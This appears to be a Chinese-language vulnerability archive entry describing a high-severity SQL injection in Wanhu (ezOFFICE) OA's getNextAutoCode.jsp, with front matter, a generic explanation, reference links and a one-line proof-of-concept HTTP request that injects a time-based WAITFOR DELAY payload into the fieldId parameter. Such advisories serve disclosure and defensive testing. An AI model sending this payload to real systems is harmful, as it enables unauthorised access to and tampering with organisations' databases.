---
title: 万户OA getNextAutoCode.jsp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户OA
published: '2025-01-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c693dbdc-da87-47a2-8857-161f2f75a2d5
biupoc_url: https://poc.biu.life/ti/XMRnVCMz2fC680KzgVCVe6_9jJqHi6sQ7pDpLhcEHwj7G7lhKMDHE0Otr2YEp-9Q3OoWVyHYbQVwbU4NN6CNIAYH8H9b
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-getNextAutoCode-sqli.html
- https://www.secevery.com/toBugInfo?id=1876583278561771521
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getAutoCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-18749).md
- https://cloud.tencent.com/developer/article/2443508
- https://mrxn.net/tag/ezOFFICE
- https://www.gm7.org/archives/3040
---

# 万户OA getNextAutoCode.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XMRnVCMz2fC680KzgVCVe6_9jJqHi6sQ7pDpLhcEHwj7G7lhKMDHE0Otr2YEp-9Q3OoWVyHYbQVwbU4NN6CNIAYH8H9b) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户OA
- **收录日期**：2025-01-07
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /defaultroot/platform/custom/custom_form/run/checkform/getNextAutoCode.jsp;.js?fieldId=1+WAITFOR+DELAY+'00:00:03'--&fieldName=2&orgName=4&tableId=3 HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户oa-getnextautocode-jsp-sql注入漏洞.http`](../../pocs/2025/2025_万户oa-getnextautocode-jsp-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c693dbdc-da87-47a2-8857-161f2f75a2d5
- https://mrxn.net/jswz/defaultroot-ezOFFICE-getNextAutoCode-sqli.html
- https://www.secevery.com/toBugInfo?id=1876583278561771521
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E5%8D%8F%E5%90%8C%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0getAutoCode%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-18749).md
- https://cloud.tencent.com/developer/article/2443508
- https://mrxn.net/tag/ezOFFICE
- https://www.gm7.org/archives/3040
